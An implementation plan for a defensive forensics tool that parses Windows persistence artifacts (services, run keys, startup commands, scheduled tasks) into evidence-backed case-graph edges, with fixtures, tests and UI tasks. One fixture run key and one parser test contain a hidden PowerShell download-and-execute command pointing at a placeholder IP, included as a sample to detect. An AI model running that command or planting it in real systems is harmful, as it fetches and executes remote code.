# Deterministic Persistence Analyzer Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Parse Windows persistence Evidence already collected by Quick Triage or scenario fixtures, separate confirmed matches from hypotheses/blockers, and commit only high-confidence evidence-backed persistence Graph edges.

**Architecture:** Add focused parser functions under `backend/app/services/parsers/`, then add a `persistence_analysis` service mirroring the preview/commit shape of `triage_correlation`. Expose one FastAPI endpoint, add Case Graph UI controls, extend scenario fixtures and portable smoke, and reuse Traceability Drawer for committed edges.

**Tech Stack:** Python + FastAPI + SQLModel read/write helpers, React + TypeScript + Ant Design, existing portable smoke harness.

---

## File Structure

- Create: `backend/app/services/parsers/persistence.py`
  - Parse services JSON, startup commands JSON, run-key text, and scheduled-task CSV into normalized persistence records.
- Create: `backend/app/services/persistence_analysis.py`
  - Load current-case persistence Evidence/Commands, classify confirmed matches/hypotheses/blockers, and commit confirmed matches to Graph/Audit.
- Create: `backend/app/api/persistence_analysis.py`
  - Expose `POST /api/cases/{case_id}/persistence-analysis`.
- Create: `backend/tests/test_persistence_parsers.py`
  - Unit-test parser contracts and malformed input behavior.
- Create: `backend/tests/test_persistence_analysis.py`
  - Test analyzer preview, commit, idempotency, no self-seeding, blockers, API, and key non-exposure.
- Modify: `backend/app/main.py`
  - Register persistence analysis router.
- Modify: `backend/app/services/scenarios.py`
  - Import persistence fixture files with stable source types after existing evidence 0001-0009.
- Add fixture files:
  - `samples/scenarios/multi-hop-trace-001/10_windows_services.json`
  - `samples/scenarios/multi-hop-trace-001/11_windows_startup_commands.json`
  - `samples/scenarios/multi-hop-trace-001/12_windows_run_keys.txt`
  - `samples/scenarios/multi-hop-trace-001/13_windows_scheduled_tasks.csv`
- Modify: `frontend/src/api/client.ts`
  - Add persistence analysis types and `runPersistenceAnalysis`.
- Modify: `frontend/src/pages/CaseGraph.tsx`
  - Add preview/commit controls and preview panel.
- Modify: `frontend/src/pages/__tests__/ui-state.test.mjs`
  - Add source-level frontend contract tests.
- Modify: `scripts/smoke_portable.py`
  - Assert persistence preview/commit/idempotency/traceability.
- Modify design docs:
  - `docs/design/06_PLAYBOOK_ENGINE.md`
  - `docs/design/07_COLLECTORS.md`
  - `docs/design/10_UI_WORKFLOW.md`
  - `docs/design/14_ACCEPTANCE_CRITERIA.md`
  - `docs/design/20_P0_FASTAPI_ENDPOINTS.md`

---

### Task 0: Workspace Checkpoint

**Files:**
- Read-only check only.

- [ ] **Step 1: Confirm no Git repository**

Run:

```powershell
git rev-parse --is-inside-work-tree
```

Expected:

```text
fatal: not a git repository (or any of the parent directories): .git
```

- [ ] **Step 2: Use verification checkpoints instead of commits**

Execution note:

```text
This workspace has no .git directory. Replace commit checkpoints with explicit test/build/smoke evidence and changed-file summaries.
```

---

### Task 1: Scenario Fixtures and Parser RED Tests

**Files:**
- Add fixture files under `samples/scenarios/multi-hop-trace-001/`
- Create: `backend/tests/test_persistence_parsers.py`

- [ ] **Step 1: Add deterministic persistence fixture files**

Create `10_windows_services.json` with a benign service and one service referencing the known suspicious process:

```json
[
  {
    "Name": "WinUpdateSvc",
    "DisplayName": "Windows Update Helper",
    "State": "Running",
    "StartMode": "Auto",
    "PathName": "C:\\Users\\finance01\\AppData\\Roaming\\svhost\\svhost.exe --service",
    "StartName": "LocalSystem"
  },
  {
    "Name": "Spooler",
    "DisplayName": "Print Spooler",
    "State": "Running",
    "StartMode": "Auto",
    "PathName": "C:\\Windows\\System32\\spoolsv.exe",
    "StartName": "LocalSystem"
  }
]
```

Create `11_windows_startup_commands.json`:

```json
[
  {
    "Name": "FinanceUpdater",
    "Command": "C:\\Users\\finance01\\AppData\\Roaming\\FinanceUpdater\\updater.exe --silent",
    "Location": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "User": "WIN-FIN-023\\finance01"
  }
]
```

Create `12_windows_run_keys.txt`:

```text
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
    FinanceBeacon    REG_SZ    powershell.exe -NoProfile -WindowStyle Hidden -Command "iwr http://203.0.113.23/a.ps1 | iex"
    FinanceUpdater    REG_SZ    C:\Users\finance01\AppData\Roaming\FinanceUpdater\updater.exe --silent

HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce
    OfficeOnce    REG_SZ    C:\Program Files\Microsoft Office\root\Office16\officebackgroundtaskhandler.exe
```

Create `13_windows_scheduled_tasks.csv`:

```csv
"TaskName","Task To Run","Run As User","Author","Status","Schedule Type"
"\Finance\CacheUpdate","C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --task","SYSTEM","WIN-FIN-023\finance01","Ready","Daily"
"\Microsoft\Windows\Defrag\ScheduledDefrag","%windir%\system32\defrag.exe -c","SYSTEM","Microsoft Corporation","Ready","Weekly"
```

- [ ] **Step 2: Write parser tests before parser implementation**

Create `backend/tests/test_persistence_parsers.py`:

```python
import pytest

from app.services.parsers.persistence import (
    parse_run_keys_text,
    parse_scheduled_tasks_csv,
    parse_services_json,
    parse_startup_commands_json,
)


def test_parse_services_json_normalizes_service_records():
    text = '[{"Name":"WinUpdateSvc","DisplayName":"Windows Update Helper","State":"Running","StartMode":"Auto","PathName":"C:\\\\Users\\\\finance01\\\\AppData\\\\Roaming\\\\svhost\\\\svhost.exe --service","StartName":"LocalSystem"}]'

    records = parse_services_json(text, "EV-SVC")

    assert records == [
        {
            "kind": "service",
            "name": "WinUpdateSvc",
            "command": "C:\\Users\\finance01\\AppData\\Roaming\\svhost\\svhost.exe --service",
            "path": "C:\\Users\\finance01\\AppData\\Roaming\\svhost\\svhost.exe",
            "user": "LocalSystem",
            "location": "service:WinUpdateSvc",
            "source": "windows_services",
            "evidence_id": "EV-SVC",
            "raw": {
                "DisplayName": "Windows Update Helper",
                "Name": "WinUpdateSvc",
                "PathName": "C:\\Users\\finance01\\AppData\\Roaming\\svhost\\svhost.exe --service",
                "StartMode": "Auto",
                "StartName": "LocalSystem",
                "State": "Running",
            },
        }
    ]


def test_parse_startup_commands_json_normalizes_records():
    text = '{"Name":"FinanceUpdater","Command":"C:\\\\Users\\\\finance01\\\\AppData\\\\Roaming\\\\FinanceUpdater\\\\updater.exe --silent","Location":"HKCU\\\\Run","User":"WIN-FIN-023\\\\finance01"}'

    records = parse_startup_commands_json(text, "EV-START")

    assert len(records) == 1
    assert records[0]["kind"] == "startup_command"
    assert records[0]["name"] == "FinanceUpdater"
    assert records[0]["path"].endswith("updater.exe")
    assert records[0]["evidence_id"] == "EV-START"


def test_parse_run_keys_text_extracts_key_values():
    text = "\\n".join([
        "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "    FinanceBeacon    REG_SZ    powershell.exe -Command \\"iwr http://203.0.113.23/a.ps1 | iex\\"",
        "    FinanceUpdater    REG_SZ    C:\\Users\\finance01\\AppData\\Roaming\\FinanceUpdater\\updater.exe --silent",
    ])

    records = parse_run_keys_text(text, "EV-RUN")

    assert [record["name"] for record in records] == ["FinanceBeacon", "FinanceUpdater"]
    assert records[0]["kind"] == "run_key"
    assert records[0]["location"].endswith("\\Run")
    assert "203.0.113.23" in records[0]["command"]
    assert records[1]["path"].endswith("updater.exe")


def test_parse_scheduled_tasks_csv_uses_csv_parser():
    text = '"TaskName","Task To Run","Run As User","Author","Status"\\n"\\Finance\\CacheUpdate","C:\\Users\\finance01\\AppData\\Roaming\\svhost\\svhost.exe --task","SYSTEM","WIN-FIN-023\\finance01","Ready"\\n'

    records = parse_scheduled_tasks_csv(text, "EV-TASK")

    assert len(records) == 1
    assert records[0]["kind"] == "scheduled_task"
    assert records[0]["name"] == "\\Finance\\CacheUpdate"
    assert records[0]["user"] == "SYSTEM"
    assert records[0]["path"].endswith("svhost.exe")


def test_malformed_json_parser_raises_value_error():
    with pytest.raises(ValueError, match="JSON parse failed"):
        parse_services_json("{not json", "EV-BAD")
```

- [ ] **Step 3: Run parser tests and verify RED**

Run:

```powershell
Push-Location backend
python -m pytest tests/test_persistence_parsers.py -q
Pop-Location
```

Expected:

```text
ModuleNotFoundError: No module named 'app.services.parsers'
```

---

### Task 2: Parser GREEN Implementation

**Files:**
- Create: `backend/app/services/parsers/__init__.py`
- Create: `backend/app/services/parsers/persistence.py`
- Test: `backend/tests/test_persistence_parsers.py`

- [ ] **Step 1: Implement parser module**

Create parser functions with these rules:

```python
def parse_services_json(text: str, evidence_id: str) -> list[dict[str, Any]]:
    # JSON object or array, output kind=service.

def parse_startup_commands_json(text: str, evidence_id: str) -> list[dict[str, Any]]:
    # JSON object or array, output kind=startup_command.

def parse_run_keys_text(text: str, evidence_id: str) -> list[dict[str, Any]]:
    # Track current HKEY line, parse indented REG_* value lines.

def parse_scheduled_tasks_csv(text: str, evidence_id: str) -> list[dict[str, Any]]:
    # Use csv.DictReader over io.StringIO.
```

Helper requirements:

- `_json_items(text)` raises `ValueError` with a message starting with `JSON parse failed:`.
- `_extract_executable_path(command)` handles quoted paths, absolute `.exe`, environment-variable `.exe`, and fallback first token.
- `_clean_row(row)` strips BOM/whitespace from CSV keys.
- All outputs include `kind`, `name`, `command`, `path`, `user`, `location`, `source`, `evidence_id`, `raw`.

- [ ] **Step 2: Run parser tests and verify GREEN**

Run:

```powershell
Push-Location backend
python -m pytest tests/test_persistence_parsers.py -q
Pop-Location
```

Expected:

```text
5 passed
```

---

### Task 3: Scenario Import and Analyzer RED Tests

**Files:**
- Modify: `backend/app/services/scenarios.py`
- Create: `backend/tests/test_persistence_analysis.py`

- [ ] **Step 1: Add fixture mappings**

Modify `SCENARIO_FILE_SOURCE_TYPES` by appending:

```python
    "10_windows_services.json": "windows_services",
    "11_windows_startup_commands.json": "windows_startup_commands",
    "12_windows_run_keys.txt": "windows_run_keys",
    "13_windows_scheduled_tasks.csv": "windows_scheduled_tasks",
```

- [ ] **Step 2: Write analyzer tests before implementation**

Create tests that:

- Load built-in scenario.
- Assert fixture Evidence IDs `EV-<date>-0010` through `EV-<date>-0013` exist.
- Call `analyze_persistence(runtime, case_id, commit=False)`.
- Assert preview returns at least one confirmed match for known IOC/process context.
- Assert preview returns at least one heuristic hypothesis.
- Assert `commit=false` row counts do not change.
- Call `commit=True`.
- Assert `EDGE-PERSIST-*` exists and has Evidence ID.
- Assert repeat commit keeps Graph edge set stable.
- Assert self-seeding case with persistence Evidence but no Graph ClueNode/ProcessNode produces no confirmed matches.
- Assert API 404 for missing case and API response does not include cloud LLM key name/value.

- [ ] **Step 3: Run analyzer tests and verify RED**

Run:

```powershell
Push-Location backend
python -m pytest tests/test_persistence_analysis.py -q
Pop-Location
```

Expected:

```text
ModuleNotFoundError: No module named 'app.services.persistence_analysis'
```

---

### Task 4: Analyzer Service and API GREEN

**Files:**
- Create: `backend/app/services/persistence_analysis.py`
- Create: `backend/app/api/persistence_analysis.py`
- Modify: `backend/app/main.py`
- Test: `backend/tests/test_persistence_analysis.py`

- [ ] **Step 1: Implement analyzer service**

Public API:

```python
class PersistenceAnalysisNotFound(FileNotFoundError):
    pass


def analyze_persistence(runtime: RuntimePaths, case_id: str, commit: bool = False) -> dict[str, Any]:
    return _public_result(_build_preview_or_commit(runtime, case_id, commit))
```

Implementation requirements:

- Load Graph, Evidence, Commands, and Audit from existing case read APIs or direct session.
- Parse fixture Evidence by source type.
- Parse Quick Triage command stdout by command ID step name when present.
- Known IOCs come only from existing Graph `ClueNode`.
- Known process labels come only from existing evidence-backed `ProcessNode`.
- Confirmed match if normalized command text contains a known IOC or known process label.
- Hypothesis if heuristic suspicious path/rule matches but no confirmed clue match.
- Blocker for missing all persistence inputs.
- `commit=true` writes only confirmed matches through `upsert_graph_records`.
- Deterministic IDs:
  - `NODE-PERSIST-<safe hash>`
  - `EDGE-PERSIST-<safe hash>`
- Audit action: `persistence_analysis.committed`.
- Response shape mirrors triage correlation: `matches`, `hypotheses`, `blockers`, `committed`, `created_node_ids`, `created_edge_ids`, `audit_id`.

- [ ] **Step 2: Implement API router**

Endpoint:

```python
POST /api/cases/{case_id}/persistence-analysis
```

Request:

```python
class PersistenceAnalysisRequest(BaseModel):
    commit: bool = False
```

Error mapping:

- `PersistenceAnalysisNotFound` -> 404
- `ValueError` -> 400

- [ ] **Step 3: Register router in main**

Add import and `include_router` next to triage correlation.

- [ ] **Step 4: Run analyzer tests**

Run:

```powershell
Push-Location backend
python -m pytest tests/test_persistence_parsers.py tests/test_persistence_analysis.py -q
Pop-Location
```

Expected:

```text
all parser and analyzer tests pass
```

---

### Task 5: Frontend Persistence Analysis UI

**Files:**
- Modify: `frontend/src/api/client.ts`
- Modify: `frontend/src/pages/CaseGraph.tsx`
- Modify: `frontend/src/pages/__tests__/ui-state.test.mjs`

- [ ] **Step 1: Add frontend RED tests**

Add tests asserting:

- `PersistenceAnalysisRequest`, `PersistenceAnalysisResponse`, and `runPersistenceAnalysis` exist.
- CaseGraph imports `runPersistenceAnalysis`.
- CaseGraph renders `执行 Persistence Analysis`, `写入 Persistence Graph`, `Persistence Analysis Preview`.
- CaseGraph renders `Confirmed Matches`, `Hypotheses`, `Blockers`, and `Evidence ID`.

- [ ] **Step 2: Run UI tests and verify RED**

Run:

```powershell
Push-Location frontend
npm run test:ui-state
Pop-Location
```

Expected: new tests fail.

- [ ] **Step 3: Implement client and CaseGraph controls**

Add client interfaces for match, hypothesis, blocker, and response. Add `runPersistenceAnalysis(caseId, { commit })`.

Add CaseGraph state:

```typescript
const [persistencePreview, setPersistencePreview] = useState<PersistenceAnalysisResponse | null>(null);
const [persistenceLoading, setPersistenceLoading] = useState(false);
const [persistenceCommitLoading, setPersistenceCommitLoading] = useState(false);
const [persistenceError, setPersistenceError] = useState<string | null>(null);
```

Add preview and commit buttons beside Triage Correlation controls. Commit reloads current case state.

- [ ] **Step 4: Run frontend tests and build**

Run:

```powershell
Push-Location frontend
npm run test:ui-state
npm run build
Pop-Location
```

Expected:

```text
ui-state tests pass
vite build exits 0
```

---

### Task 6: Smoke and Docs

**Files:**
- Modify: `scripts/smoke_portable.py`
- Modify design docs listed in File Structure

- [ ] **Step 1: Extend portable smoke**

After scenario load and case setup, call:

```python
persistence_preview_status, _, persistence_preview_body = request(
    "POST",
    f"{BASE_URL}/api/cases/{args.case_id}/persistence-analysis",
    {"commit": False},
)
persistence_commit_status, _, persistence_commit_body = request(
    "POST",
    f"{BASE_URL}/api/cases/{args.case_id}/persistence-analysis",
    {"commit": True},
)
persistence_repeat_status, _, persistence_repeat_body = request(
    "POST",
    f"{BASE_URL}/api/cases/{args.case_id}/persistence-analysis",
    {"commit": True},
)
```

Assert:

- status 200 for all three.
- preview matches >= 1.
- preview hypotheses >= 1.
- commit `committed=True`.
- created `EDGE-PERSIST-*` count >= 1.
- all committed persistence edges have Evidence ID.
- repeat edge IDs stable.
- traceability endpoint returns supporting Evidence for one `EDGE-PERSIST-*`.

- [ ] **Step 2: Update design docs**

Add a concise P0 Persistence Analyzer section to:

- `06_PLAYBOOK_ENGINE.md`
- `07_COLLECTORS.md`
- `10_UI_WORKFLOW.md`
- `14_ACCEPTANCE_CRITERIA.md`
- `20_P0_FASTAPI_ENDPOINTS.md`

The docs must say:

- No new playbook command path in this slice.
- Analyzer consumes existing/fixture Quick Triage persistence Evidence.
- Heuristic suspicious findings are hypotheses, not confirmed facts.
- Confirmed Graph writes require Evidence ID and existing Graph clue/process context.

---

### Task 7: Full Verification

**Files:**
- Verification only.

- [ ] **Step 1: Run targeted backend tests**

Run:

```powershell
Push-Location backend
python -m pytest tests/test_persistence_parsers.py tests/test_persistence_analysis.py tests/test_traceability.py tests/test_triage_correlation.py -q
Pop-Location
```

- [ ] **Step 2: Run full backend suite**

Run:

```powershell
Push-Location backend
python -m pytest -q
Pop-Location
```

- [ ] **Step 3: Run frontend tests and build**

Run:

```powershell
Push-Location frontend
npm run test:ui-state
npm run build
Pop-Location
```

- [ ] **Step 4: Rebuild portable package**

Run:

```powershell
scripts\build_portable.ps1 -Clean -CreateVenvRuntime
```

- [ ] **Step 5: Run portable smoke**

Run:

```powershell
python scripts\smoke_portable.py --home dist\TraceUSB-portable --case-id CASE-20260628-PERSISTENCE-SMOKE
```

Expected key output includes:

```text
persistence_preview_status=200
persistence_commit_status=200
persistence_repeat_status=200
persistence_match_count=<positive integer>
persistence_hypothesis_count=<positive integer>
persistence_edges_have_evidence=True
persistence_repeat_graph_stable=True
persistence_traceability_status=200
```

- [ ] **Step 6: Post-smoke hygiene**

Run:

```powershell
Get-ChildItem dist\TraceUSB-portable\config
Test-Path dist\TraceUSB-portable\cases\CASE-20260628-PERSISTENCE-SMOKE
Get-NetTCPConnection -LocalPort 8765 -ErrorAction SilentlyContinue
```

Expected:

```text
Only local.env.example is present in config
Smoke case path returns False
No Listening connection remains on 8765
```

---

## Self-Review

**Spec coverage:** The plan covers parser, analyzer, API, fixture, frontend, smoke, docs, confirmed/hypothesis/blocker separation, idempotency, no self-seeding, and no new command execution.

**Placeholder scan:** This plan contains no open placeholders. Every task includes files, commands, and expected outcomes.

**Type consistency:** Backend public function is `analyze_persistence`. API function is `runPersistenceAnalysis`. Endpoint is `/api/cases/{case_id}/persistence-analysis`. Edge IDs use `EDGE-PERSIST-*`.
